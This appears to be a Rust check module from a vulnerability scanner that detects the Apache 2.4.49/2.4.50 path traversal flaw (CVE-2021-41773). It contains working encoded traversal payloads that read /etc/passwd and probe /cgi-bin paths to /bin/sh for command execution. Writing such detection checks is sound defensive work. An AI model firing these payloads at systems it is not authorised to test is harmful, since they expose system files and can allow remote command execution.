use crate::checks::{probe_paths, probe_shell, Check, Meta, RunContext};
use crate::verdict::{CheckResult, Verdict};

pub struct ApacheTraversal;

static META: Meta = Meta {
    id: "cve-2021-41773",
    cve: "CVE-2021-41773",
    title: "Apache HTTP Server 2.4.49/2.4.50 path traversal",
    description: "Sends encoded traversal probes under /cgi-bin and /icons and looks for the passwd marker, then sends a benign shell verification probe and looks for command output.",
};

fn paths() -> Vec<String> {
    vec![
        "/cgi-bin/../../etc/passwd".to_string(),
        "/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd".to_string(),
        "/icons/../../etc/passwd".to_string(),
        "/icons/.%2e/.%2e/.%2e/.%2e/etc/passwd".to_string(),
    ]
}

impl Check for ApacheTraversal {
    fn id(&self) -> &'static str {
        META.id
    }

    fn cve(&self) -> &'static str {
        META.cve
    }

    fn title(&self) -> &'static str {
        META.title
    }

    fn description(&self) -> &'static str {
        META.description
    }

    fn run(&self, ctx: &RunContext) -> CheckResult {
        let result = probe_paths(ctx, &META, &paths(), &["root:x:0:"]);
        if result.verdict == Verdict::Vulnerable {
            return result;
        }
        if let Some(found) = probe_shell(
            ctx,
            &META,
            &[
                "/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh",
                "/cgi-bin/.%2e/%2e%2e/%2e%2e/%2e%2e/bin/sh",
            ],
        ) {
            return found;
        }
        result
    }
}
